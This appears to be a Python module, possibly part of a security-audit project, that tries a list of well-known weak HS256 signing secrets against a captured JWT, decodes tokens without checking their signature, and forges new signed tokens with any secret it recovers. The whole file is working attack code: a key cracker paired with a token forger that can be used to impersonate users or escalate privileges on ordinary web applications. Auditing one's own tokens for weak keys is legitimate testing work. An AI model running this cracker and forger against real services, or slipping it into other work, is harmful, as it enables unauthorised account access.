"""Try a short list of famously weak HS256 signing keys against a captured JWT.

Pure standard-library HMAC: no network calls, and no dependency on a JWT
library being installed, which this project's own HS256 tokens do not need.
"""

from __future__ import annotations

import base64
import hashlib
import hmac
import json
from typing import Any

# Keys that appear verbatim in public tutorials, scaffolding and example configs.
WEAK_JWT_SECRETS = (
    "secret",
    "random",
    "changeme",
    "change-me",
    "password",
    "123456",
    "test",
    "testing",
    "dev",
    "development",
    "insecure",
    "admin",
    "jwtsecret",
    "jwt_secret",
    "mysecretkey",
    "your-256-bit-secret",
    "supersecret",
    "secretkey",
)


def _b64url_decode(segment: str) -> bytes:
    return base64.urlsafe_b64decode(segment + "=" * (-len(segment) % 4))


def _b64url_encode(data: bytes) -> str:
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode("ascii")


def decode_unverified(token: str) -> tuple[dict[str, Any], dict[str, Any]] | None:
    """Return (header, payload) read without checking the signature, or None if not a 3-part JWT."""
    parts = token.split(".")
    if len(parts) != 3:
        return None
    try:
        header = json.loads(_b64url_decode(parts[0]))
        payload = json.loads(_b64url_decode(parts[1]))
    except (ValueError, TypeError):
        return None
    if not isinstance(header, dict) or not isinstance(payload, dict):
        return None
    return header, payload


def crack_hs256_secret(token: str, candidates: tuple[str, ...] = WEAK_JWT_SECRETS) -> str | None:
    """Return the first candidate whose HMAC-SHA256 reproduces the token's own signature, or None."""
    parts = token.split(".")
    if len(parts) != 3:
        return None
    signing_input = f"{parts[0]}.{parts[1]}".encode()
    try:
        signature = _b64url_decode(parts[2])
    except (ValueError, TypeError):
        return None
    for secret in candidates:
        guess = hmac.new(secret.encode(), signing_input, hashlib.sha256).digest()
        if hmac.compare_digest(guess, signature):
            return secret
    return None


def forge_hs256_jwt(header: dict[str, Any], payload: dict[str, Any], secret: str) -> str:
    """Sign a new token with the cracked secret, to prove it actually grants access."""
    header_b64 = _b64url_encode(json.dumps(header, separators=(",", ":")).encode())
    payload_b64 = _b64url_encode(json.dumps(payload, separators=(",", ":")).encode())
    signing_input = f"{header_b64}.{payload_b64}".encode()
    signature = hmac.new(secret.encode(), signing_input, hashlib.sha256).digest()
    return f"{header_b64}.{payload_b64}.{_b64url_encode(signature)}"
